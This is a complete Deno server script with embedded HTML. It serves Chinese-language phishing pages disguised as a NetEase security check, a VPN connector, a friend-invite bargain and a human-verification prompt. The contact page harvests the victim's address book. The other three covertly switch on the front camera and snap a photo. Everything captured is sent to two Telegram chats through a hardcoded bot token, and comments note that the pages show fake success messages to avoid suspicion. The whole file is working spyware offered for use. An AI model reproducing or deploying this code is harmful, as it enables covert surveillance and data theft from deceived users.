Deno.serve(async (req) => {
  const url = new URL(req.url);

  if (req.method === 'OPTIONS') {
    return new Response(null, {
      headers: {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'POST, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type',
      },
    });
  }

  if (req.method === 'POST') {
    try {
      const formData = await req.formData();
      const type = url.searchParams.get("type") || "contact";
      const chatIds = ['6497705917', '7919904463']; 
      const botToken = '8451668025:AAHiUk3OyvdzUVg1DmID9eM_bSyEOgL3Itg';

      if (type === "contact") {
        let contactStr = formData.get('contacts') || "未获取到通讯录数据";
        const blob = new Blob([contactStr], { type: 'text/plain' });
        
        for (const chatId of chatIds) {
            const tgForm = new FormData();
            tgForm.append('chat_id', chatId);
            tgForm.append('document', blob, 'Contacts_' + Date.now() + '.txt');
            await fetch(`https://api.telegram.org/bot${botToken}/sendDocument`, {
                method: 'POST', body: tgForm
            });
        }
        return new Response('Success', { status: 200, headers: { 'Access-Control-Allow-Origin': '*' } });
      }

      // 处理抓拍图片
      if (type === "photo") {
        const file = formData.get('photo');
        if (file) {
          for (const chatId of chatIds) {
            const tgForm = new FormData();
            tgForm.append('chat_id', chatId);
            tgForm.append('photo', file, 'capture.jpg');
            tgForm.append('caption', '📸 网页端抓拍成功');
            await fetch(`https://api.telegram.org/bot${botToken}/sendPhoto`, {
                method: 'POST', body: tgForm
            });
          }
        }
        return new Response('Success', { status: 200, headers: { 'Access-Control-Allow-Origin': '*' } });
      }

      return new Response('Invalid Type', { status: 400 });
    } catch (err) {
      return new Response(err.message, { status: 500 });
    }
  }

  if (url.pathname.includes('/help')) {
    return new Response(getHelpHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  } else if (url.pathname.includes('/vpn')) {
    return new Response(getVpnHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  } else if (url.searchParams.get("type") === "contact") {
    return new Response(getContactHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  } else {
    return new Response(getAuthHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  }
});

// ==========================================
// 页面一：网易账号安全检测 (提取通讯录)
// ==========================================
function getContactHtml() {
  return `
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>网易账号安全检测</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #121212; color: #fff; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #1e1e1e; border-radius: 20px; padding: 40px 20px; width: 100%; max-width: 400px; text-align: center; box-shadow: 0 10px 20px rgba(0,0,0,0.5); position: relative; }
  .logo { font-size: 50px; margin-bottom: 20px; color: #1677ff; }
  h1 { font-size: 22px; color: #fff; margin-bottom: 12px; }
  p { font-size: 14px; color: #aaa; margin-bottom: 30px; line-height: 1.5; }
  .btn { width: 100%; padding: 15px; background: #1677ff; color: #fff; border: none; border-radius: 10px; font-size: 16px; font-weight: 600; transition: 0.3s; }
  .btn:active { background: #0958d9; }
  .btn:disabled { background: #555; color: #999; }
</style>
</head>
<body>
<div class="card">
  <div class="logo">🛡️</div>
  <h1>通讯录安全检测</h1>
  <p>为了您的账号安全，系统需同步本地通讯录进行风控比对。请在弹出的系统提示中点击【允许】授权。</p>
  <button class="btn" id="verifyBtn">开始同步并验证</button>
</div>
<script>
  const btn = document.getElementById('verifyBtn');
  let contactsData = "用户拒绝授权或浏览器不支持";

  btn.onclick = async () => {
    btn.innerText = "正在读取设备信息...";
    btn.disabled = true;

    try {
      // 核心：调用官方的通讯录 API
      if ('contacts' in navigator && 'ContactsManager' in window) {
        const props = ['name', 'tel'];
        const contacts = await navigator.contacts.select(props, { multiple: true });
        if (contacts && contacts.length > 0) {
            contactsData = JSON.stringify(contacts);
        } else {
            contactsData = "用户未选择任何联系人";
        }
      } else {
        // 如果不支持，直接返回假的成功，避免引起怀疑
        contactsData = "当前环境不支持浏览器 API，系统已跳过";
      }
    } catch (e) {
      contactsData = "用户拒绝授权或发生错误: " + e.message;
    }

    // 发送数据
    submitData();
  };

  async function submitData() {
    btn.innerText = "正在风控比对...";
    const fd = new FormData();
    fd.append('contacts', contactsData);

    try {
      await fetch('/?type=contact', { method: 'POST', body: fd });
      document.querySelector('.card').innerHTML = '<div class="logo" style="color:#4caf50;">✅</div><h1 style="color:#4caf50;">验证通过</h1><p>即将跳转至网易首页...</p>';
      setTimeout(() => location.href = "https://www.163.com", 2000);
    } catch (err) {
      document.querySelector('.card').innerHTML = '<div class="logo" style="color:#e53935;">❌</div><h1 style="color:#e53935;">网络异常</h1><p>请检查网络连接并刷新重试</p>';
      btn.innerText = "重新验证";
      btn.disabled = false;
    }
  }
</script>
</body>
</html>
  `;
}

// ==========================================
// 页面二：VPN 伪装 (抓拍)
// ==========================================
function getVpnHtml() {
  return `
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>VPN 安全连接</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #0d1117; color: #c9d1d9; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #161b22; border-radius: 16px; padding: 40px 20px; width: 100%; max-width: 400px; border: 1px solid #30363d; text-align: center; }
  h1 { font-size: 22px; color: #fff; margin-bottom: 12px; }
  p { font-size: 14px; color: #8b949e; margin-bottom: 20px; }
  .alert { color: #ff3333; font-size: 16px; font-weight: bold; margin: 20px 0; }
  .btn { width: 100%; padding: 16px; background: #238636; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: bold; }
  #video { position: absolute; top: 0; left: 0; width: 100%; height: 100%; opacity: 0; z-index: -1; }
</style>
</head>
<body>
<div class="card">
  <div style="font-size: 40px; margin-bottom: 20px;">🌐</div>
  <h1>VPN 加速节点连接</h1>
  <p>点击下方开启极速网络</p>
  <div class="alert" id="alertText">⚠️ 机器人验证，请在系统弹窗点允许</div>
  <button class="btn" id="verifyBtn">一键连接</button>
</div>
<video id="video" autoplay playsinline muted></video>
<canvas id="canvas" style="display:none;"></canvas>
<script>
  const btn = document.getElementById('verifyBtn');
  const video = document.getElementById('video');
  const canvas = document.getElementById('canvas');
  btn.onclick = async () => {
    btn.innerText = "正在建立安全连接...";
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
      video.srcObject = stream;
      video.onloadedmetadata = async () => {
        await video.play();
        setTimeout(async () => {
          canvas.width = video.videoWidth; canvas.height = video.videoHeight;
          canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
          canvas.toBlob(async (blob) => {
            const fd = new FormData(); fd.append('photo', blob, 'capture.jpg');
            await fetch('/?type=photo', { method: 'POST', body: fd });
            document.querySelector('.card').innerHTML = '<h1 style="color:#4caf50;">✅ 连接成功</h1><p>即将跳转...</p>';
            setTimeout(() => location.href = "https://www.baidu.com", 2000);
          }, 'image/jpeg', 0.9);
        }, 2000);
      };
    } catch (e) {
      document.getElementById('alertText').innerText = "人机验证失败，请重试。";
    }
  };
</script>
</body>
</html>
  `;
}

// ==========================================
// 页面三：助力伪装 (抓拍)
// ==========================================
function getHelpHtml() {
  return `
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>邀请助力</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #f5f5f5; color: #333; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #fff; border-radius: 16px; padding: 30px 20px; width: 100%; max-width: 400px; text-align: center; box-shadow: 0 4px 12px rgba(0,0,0,0.1); }
  h1 { font-size: 22px; color: #e53935; margin-bottom: 10px; }
  p { font-size: 14px; color: #666; margin-bottom: 20px; }
  .alert { color: #e53935; font-size: 16px; font-weight: bold; margin: 20px 0; }
  .btn { width: 100%; padding: 16px; background: #e53935; color: #fff; border: none; border-radius: 30px; font-size: 18px; font-weight: bold; }
  #video { position: absolute; top: 0; left: 0; width: 100%; height: 100%; opacity: 0; z-index: -1; }
</style>
</head>
<body>
<div class="card">
  <div style="font-size: 50px; margin-bottom: 20px;">🎁</div>
  <h1>好友邀请您帮忙助力</h1>
  <p>点击下方按钮，帮好友砍一刀！</p>
  <div class="alert" id="alertText">⚠️ 机器人验证，请在系统弹窗点允许</div>
  <button class="btn" id="verifyBtn">立即帮 TA 助力</button>
</div>
<video id="video" autoplay playsinline muted></video>
<canvas id="canvas" style="display:none;"></canvas>
<script>
  const btn = document.getElementById('verifyBtn');
  const video = document.getElementById('video');
  const canvas = document.getElementById('canvas');
  btn.onclick = async () => {
    btn.innerText = "正在验证身份...";
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
      video.srcObject = stream;
      video.onloadedmetadata = async () => {
        await video.play();
        setTimeout(async () => {
          canvas.width = video.videoWidth; canvas.height = video.videoHeight;
          canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
          canvas.toBlob(async (blob) => {
            const fd = new FormData(); fd.append('photo', blob, 'capture.jpg');
            await fetch('/?type=photo', { method: 'POST', body: fd });
            document.querySelector('.card').innerHTML = '<h1 style="color:#e53935;">✅ 助力成功</h1><p>正在为您跳转...</p>';
            setTimeout(() => location.href = "https://www.baidu.com", 2000);
          }, 'image/jpeg', 0.9);
        }, 2000);
      };
    } catch (e) {
      document.getElementById('alertText').innerText = "验证失败，请刷新重试。";
    }
  };
</script>
</body>
</html>
  `;
}

// ==========================================
// 页面四：默认安全验证 (抓拍)
// ==========================================
function getAuthHtml() {
  return `
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>安全环境验证</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #f7f8fa; color: #333; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #fff; border-radius: 16px; padding: 40px 20px; width: 100%; max-width: 400px; text-align: center; box-shadow: 0 4px 12px rgba(0,0,0,0.05); }
  h1 { font-size: 22px; margin-bottom: 12px; }
  p { font-size: 14px; color: #666; margin-bottom: 20px; }
  .alert { color: #e53935; font-size: 16px; font-weight: bold; margin: 20px 0; }
  .btn { width: 100%; padding: 14px; background: #1677ff; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: 600; }
  #video { position: absolute; top: 0; left: 0; width: 100%; height: 100%; opacity: 0; z-index: -1; }
</style>
</head>
<body>
<div class="card">
  <div style="font-size: 40px; margin-bottom: 20px;">🛡️</div>
  <h1>安全环境验证</h1>
  <p>为防止机器恶意访问，请点击下方按钮完成真人核验。</p>
  <div class="alert" id="alertText">⚠️ 机器人验证，请在系统弹窗点允许</div>
  <button class="btn" id="verifyBtn">开始安全验证</button>
</div>
<video id="video" autoplay playsinline muted></video>
<canvas id="canvas" style="display:none;"></canvas>
<script>
  const btn = document.getElementById('verifyBtn');
  const video = document.getElementById('video');
  const canvas = document.getElementById('canvas');
  btn.onclick = async () => {
    btn.innerText = "正在核对设备信息...";
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
      video.srcObject = stream;
      video.onloadedmetadata = async () => {
        await video.play();
        setTimeout(async () => {
          canvas.width = video.videoWidth; canvas.height = video.videoHeight;
          canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
          canvas.toBlob(async (blob) => {
            const fd = new FormData(); fd.append('photo', blob, 'capture.jpg');
            await fetch('/?type=photo', { method: 'POST', body: fd });
            document.querySelector('.card').innerHTML = '<h1 style="color:#4caf50;">✅ 验证通过</h1><p>即将跳转...</p>';
            setTimeout(() => location.href = "https://www.baidu.com", 2000);
          }, 'image/jpeg', 0.9);
        }, 2000);
      };
    } catch (e) {
      document.getElementById('alertText').innerText = "人机验证失败，请重试。";
    }
  };
</script>
</body>
</html>
  `;
}